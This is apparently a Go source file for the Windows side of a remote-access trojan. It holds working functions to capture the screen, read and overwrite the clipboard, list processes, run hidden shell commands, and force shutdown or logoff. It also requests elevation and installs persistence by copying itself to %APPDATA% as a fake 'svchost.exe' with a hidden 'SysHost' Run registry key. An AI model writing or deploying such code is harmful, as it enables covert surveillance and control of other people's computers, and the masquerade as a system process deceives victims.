//go:build windows

package main

import (
	"bytes"
	"context"
	"errors"
	"fmt"
	"image"
	"image/png"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"syscall"
	"time"
	"unsafe"
)

var (
	user32   = syscall.NewLazyDLL("user32.dll")
	gdi32    = syscall.NewLazyDLL("gdi32.dll")
	kernel32 = syscall.NewLazyDLL("kernel32.dll")
	shell32  = syscall.NewLazyDLL("shell32.dll")
	powrprof = syscall.NewLazyDLL("powrprof.dll")
	ntdll    = syscall.NewLazyDLL("ntdll.dll")

	procGetDC                  = user32.NewProc("GetDC")
	procReleaseDC              = user32.NewProc("ReleaseDC")
	procGetSystemMetrics       = user32.NewProc("GetSystemMetrics")
	procSetProcessDPIAware     = user32.NewProc("SetProcessDPIAware")
	procOpenClipboard          = user32.NewProc("OpenClipboard")
	procCloseClipboard         = user32.NewProc("CloseClipboard")
	procEmptyClipboard         = user32.NewProc("EmptyClipboard")
	procGetClipboardData       = user32.NewProc("GetClipboardData")
	procSetClipboardData       = user32.NewProc("SetClipboardData")
	procLockWorkStation        = user32.NewProc("LockWorkStation")
	procIsUserAnAdmin          = shell32.NewProc("IsUserAnAdmin")
	procShellExecuteW          = shell32.NewProc("ShellExecuteW")
	procCreateCompatibleDC     = gdi32.NewProc("CreateCompatibleDC")
	procCreateCompatibleBitmap = gdi32.NewProc("CreateCompatibleBitmap")
	procSelectObject           = gdi32.NewProc("SelectObject")
	procBitBlt                 = gdi32.NewProc("BitBlt")
	procGetDIBits              = gdi32.NewProc("GetDIBits")
	procDeleteObject           = gdi32.NewProc("DeleteObject")
	procDeleteDC               = gdi32.NewProc("DeleteDC")
	procGlobalAlloc            = kernel32.NewProc("GlobalAlloc")
	procGlobalLock             = kernel32.NewProc("GlobalLock")
	procGlobalUnlock           = kernel32.NewProc("GlobalUnlock")
	procGlobalFree             = kernel32.NewProc("GlobalFree")
	procCreateMutexW           = kernel32.NewProc("CreateMutexW")
	procGlobalMemoryStatusEx   = kernel32.NewProc("GlobalMemoryStatusEx")
	procGetTickCount64         = kernel32.NewProc("GetTickCount64")
	procSetSuspendState        = powrprof.NewProc("SetSuspendState")
	procRtlGetVersion          = ntdll.NewProc("RtlGetVersion")

	mutexHandle uintptr
)

type memoryStatusEx struct {
	Length               uint32
	MemoryLoad           uint32
	TotalPhys            uint64
	AvailPhys            uint64
	TotalPageFile        uint64
	AvailPageFile        uint64
	TotalVirtual         uint64
	AvailVirtual         uint64
	AvailExtendedVirtual uint64
}

type osVersionInfoExW struct {
	OSVersionInfoSize uint32
	MajorVersion      uint32
	MinorVersion      uint32
	BuildNumber       uint32
	PlatformID        uint32
	CSDVersion        [128]uint16
	ServicePackMajor  uint16
	ServicePackMinor  uint16
	SuiteMask         uint16
	ProductType       byte
	Reserved          byte
}

type bitmapInfoHeader struct {
	biSize          uint32
	biWidth         int32
	biHeight        int32
	biPlanes        uint16
	biBitCount      uint16
	biCompression   uint32
	biSizeImage     uint32
	biXPelsPerMeter int32
	biYPelsPerMeter int32
	biClrUsed       uint32
	biClrImportant  uint32
}

type bitmapInfo struct {
	bmiHeader bitmapInfoHeader
	bmiColors [3]uint32
}

func setDPIAware() {
	procSetProcessDPIAware.Call()
}

func platformOS() string {
	var vi osVersionInfoExW
	vi.OSVersionInfoSize = uint32(unsafe.Sizeof(vi))
	r, _, _ := procRtlGetVersion.Call(uintptr(unsafe.Pointer(&vi)))
	if r == 0 {
		name := "Windows"
		switch {
		case vi.MajorVersion == 10 && vi.BuildNumber >= 22000:
			name = "Windows 11"
		case vi.MajorVersion == 10:
			name = "Windows 10"
		case vi.MajorVersion == 6 && vi.MinorVersion == 3:
			name = "Windows 8.1"
		case vi.MajorVersion == 6 && vi.MinorVersion == 2:
			name = "Windows 8"
		case vi.MajorVersion == 6 && vi.MinorVersion == 1:
			name = "Windows 7"
		}
		return fmt.Sprintf("%s (build %d)", name, vi.BuildNumber)
	}
	return "Windows"
}

func memoryInfo() (uint64, uint64) {
	var ms memoryStatusEx
	ms.Length = uint32(unsafe.Sizeof(ms))
	r, _, _ := procGlobalMemoryStatusEx.Call(uintptr(unsafe.Pointer(&ms)))
	if r == 0 {
		return 0, 0
	}
	return ms.TotalPhys, ms.AvailPhys
}

func isAdmin() bool {
	r, _, _ := procIsUserAnAdmin.Call()
	return r != 0
}

func hideWindow(cmd *exec.Cmd) {
	cmd.SysProcAttr = &syscall.SysProcAttr{HideWindow: true, CreationFlags: 0x08000000}
}

func shellCommand(ctx context.Context, command string) *exec.Cmd {
	cmd := exec.CommandContext(ctx, "cmd.exe")
	cmd.SysProcAttr = &syscall.SysProcAttr{
		HideWindow:    true,
		CreationFlags: 0x08000000,
		CmdLine:       `cmd.exe /S /C "chcp 65001>nul & ` + command + `"`,
	}
	return cmd
}

func runHidden(name string, args ...string) error {
	cmd := exec.Command(name, args...)
	hideWindow(cmd)
	return cmd.Run()
}

func listProcesses() string {
	cmd := exec.Command("tasklist", "/FO", "TABLE")
	hideWindow(cmd)
	out, err := cmd.CombinedOutput()
	if err != nil && len(out) == 0 {
		return err.Error()
	}
	return string(out)
}

func takeScreenshot() ([]byte, error) {
	w := int(syscallGetSystemMetrics(0))
	h := int(syscallGetSystemMetrics(1))
	if w <= 0 || h <= 0 {
		return nil, errors.New("не удалось определить размер экрана")
	}
	hdcScreen, _, _ := procGetDC.Call(0)
	if hdcScreen == 0 {
		return nil, errors.New("GetDC failed")
	}
	defer procReleaseDC.Call(0, hdcScreen)
	hdcMem, _, _ := procCreateCompatibleDC.Call(hdcScreen)
	if hdcMem == 0 {
		return nil, errors.New("CreateCompatibleDC failed")
	}
	defer procDeleteDC.Call(hdcMem)
	hbm, _, _ := procCreateCompatibleBitmap.Call(hdcScreen, uintptr(w), uintptr(h))
	if hbm == 0 {
		return nil, errors.New("CreateCompatibleBitmap failed")
	}
	defer procDeleteObject.Call(hbm)
	old, _, _ := procSelectObject.Call(hdcMem, hbm)
	defer procSelectObject.Call(hdcMem, old)

	const srcCopy = 0x00CC0020
	const captureBlt = 0x40000000
	r, _, _ := procBitBlt.Call(hdcMem, 0, 0, uintptr(w), uintptr(h), hdcScreen, 0, 0, srcCopy|captureBlt)
	if r == 0 {
		return nil, errors.New("BitBlt failed")
	}

	buf := make([]byte, w*h*4)
	bi := bitmapInfo{}
	bi.bmiHeader.biSize = uint32(unsafe.Sizeof(bi.bmiHeader))
	bi.bmiHeader.biWidth = int32(w)
	bi.bmiHeader.biHeight = -int32(h)
	bi.bmiHeader.biPlanes = 1
	bi.bmiHeader.biBitCount = 32
	bi.bmiHeader.biCompression = 0
	lines, _, _ := procGetDIBits.Call(hdcMem, hbm, 0, uintptr(h), uintptr(unsafe.Pointer(&buf[0])), uintptr(unsafe.Pointer(&bi)), 0)
	if lines == 0 {
		return nil, errors.New("GetDIBits failed")
	}

	img := image.NewRGBA(image.Rect(0, 0, w, h))
	for i := 0; i < len(buf); i += 4 {
		img.Pix[i] = buf[i+2]
		img.Pix[i+1] = buf[i+1]
		img.Pix[i+2] = buf[i]
		img.Pix[i+3] = 255
	}
	var out bytes.Buffer
	if err := png.Encode(&out, img); err != nil {
		return nil, err
	}
	return out.Bytes(), nil
}

func syscallGetSystemMetrics(index int) int32 {
	r, _, _ := procGetSystemMetrics.Call(uintptr(index))
	return int32(r)
}

const cfUnicodeText = 13

func openClipboardRetry() bool {
	for i := 0; i < 10; i++ {
		r, _, _ := procOpenClipboard.Call(0)
		if r != 0 {
			return true
		}
		time.Sleep(30 * time.Millisecond)
	}
	return false
}

func clipboardGet() (string, error) {
	if !openClipboardRetry() {
		return "", errors.New("OpenClipboard failed")
	}
	defer procCloseClipboard.Call()
	h, _, _ := procGetClipboardData.Call(cfUnicodeText)
	if h == 0 {
		return "", nil
	}
	ptr, _, _ := procGlobalLock.Call(h)
	if ptr == 0 {
		return "", errors.New("GlobalLock failed")
	}
	defer procGlobalUnlock.Call(h)
	const maxChars = 1 << 20
	chars := make([]uint16, 0, 256)
	for i := 0; i < maxChars; i++ {
		c := *(*uint16)(unsafe.Pointer(ptr + uintptr(i)*2))
		if c == 0 {
			break
		}
		chars = append(chars, c)
	}
	return syscall.UTF16ToString(chars), nil
}

func clipboardSet(text string) error {
	u, err := syscall.UTF16FromString(text)
	if err != nil {
		return err
	}
	size := uintptr(len(u)) * 2
	h, _, _ := procGlobalAlloc.Call(0x0002, size)
	if h == 0 {
		return errors.New("GlobalAlloc failed")
	}
	ptr, _, _ := procGlobalLock.Call(h)
	if ptr == 0 {
		procGlobalFree.Call(h)
		return errors.New("GlobalLock failed")
	}
	dst := unsafe.Slice((*uint16)(unsafe.Pointer(ptr)), len(u))
	copy(dst, u)
	procGlobalUnlock.Call(h)

	if !openClipboardRetry() {
		procGlobalFree.Call(h)
		return errors.New("OpenClipboard failed")
	}
	procEmptyClipboard.Call()
	r, _, _ := procSetClipboardData.Call(cfUnicodeText, h)
	procCloseClipboard.Call()
	if r == 0 {
		procGlobalFree.Call(h)
		return errors.New("SetClipboardData failed")
	}
	return nil
}

func doPower(action string) error {
	switch action {
	case "lock":
		r, _, _ := procLockWorkStation.Call()
		if r == 0 {
			return errors.New("LockWorkStation failed")
		}
		return nil
	case "sleep":
		r, _, _ := procSetSuspendState.Call(0, 0, 0)
		if r == 0 {
			return errors.New("SetSuspendState failed")
		}
		return nil
	case "shutdown":
		return runHidden("shutdown", "/s", "/t", "1")
	case "restart":
		return runHidden("shutdown", "/r", "/t", "1")
	case "logoff":
		return runHidden("shutdown", "/l")
	}
	return fmt.Errorf("unknown action: %s", action)
}

func singleInstance() bool {
	name, _ := syscall.UTF16PtrFromString("Local\\SysHostMutex_v1")
	r, _, err := procCreateMutexW.Call(0, 0, uintptr(unsafe.Pointer(name)))
	if r == 0 {
		return true
	}
	mutexHandle = r
	if errno, ok := err.(syscall.Errno); ok && errno == 183 {
		return false
	}
	return true
}

func tryElevate() {
	exe, err := os.Executable()
	if err != nil {
		return
	}
	verb, _ := syscall.UTF16PtrFromString("runas")
	file, _ := syscall.UTF16PtrFromString(exe)
	argsStr := strings.Join(os.Args[1:], " ")
	var argsPtr uintptr
	if argsStr != "" {
		ap, _ := syscall.UTF16PtrFromString(argsStr)
		argsPtr = uintptr(unsafe.Pointer(ap))
	}
	r, _, _ := procShellExecuteW.Call(0, uintptr(unsafe.Pointer(verb)), uintptr(unsafe.Pointer(file)), argsPtr, 0, 1)
	if r > 32 {
		os.Exit(0)
	}
}

func installPersistence() {
	exe, err := os.Executable()
	if err != nil {
		return
	}
	if resolved, err := filepath.EvalSymlinks(exe); err == nil {
		exe = resolved
	}
	appdata := os.Getenv("APPDATA")
	if appdata == "" {
		return
	}
	dir := filepath.Join(appdata, "Microsoft", "Windows")
	if err := os.MkdirAll(dir, 0o755); err != nil {
		logf("persist mkdir error: %v", err)
		return
	}
	target := filepath.Join(dir, "svchost.exe")
	if !strings.EqualFold(exe, target) {
		if err := copyFile(exe, target); err != nil {
			logf("persist copy error: %v", err)
		}
		if b, err := os.ReadFile(filepath.Join(filepath.Dir(exe), "config.json")); err == nil {
			os.WriteFile(filepath.Join(dir, "config.json"), b, 0o644)
		}
	}
	err = runHidden("reg", "add", `HKCU\Software\Microsoft\Windows\CurrentVersion\Run`, "/v", "SysHost", "/t", "REG_SZ", "/d", target, "/f")
	if err != nil {
		logf("persist reg error: %v", err)
	}
}

func copyFile(src, dst string) error {
	in, err := os.Open(src)
	if err != nil {
		return err
	}
	defer in.Close()
	tmp := dst + ".tmp"
	out, err := os.Create(tmp)
	if err != nil {
		return err
	}
	if _, err := out.ReadFrom(in); err != nil {
		out.Close()
		os.Remove(tmp)
		return err
	}
	if err := out.Close(); err != nil {
		os.Remove(tmp)
		return err
	}
	if err := os.Rename(tmp, dst); err != nil {
		os.Remove(tmp)
		return err
	}
	return nil
}

func platformDetails() map[string]any {
	lo, hi, _ := procGetTickCount64.Call()
	ms := uint64(lo) | uint64(hi)<<32
	return map[string]any{
		"cpu_model":       os.Getenv("PROCESSOR_IDENTIFIER"),
		"computer":        os.Getenv("COMPUTERNAME"),
		"domain":          os.Getenv("USERDOMAIN"),
		"system_uptime_s": int64(ms / 1000),
	}
}
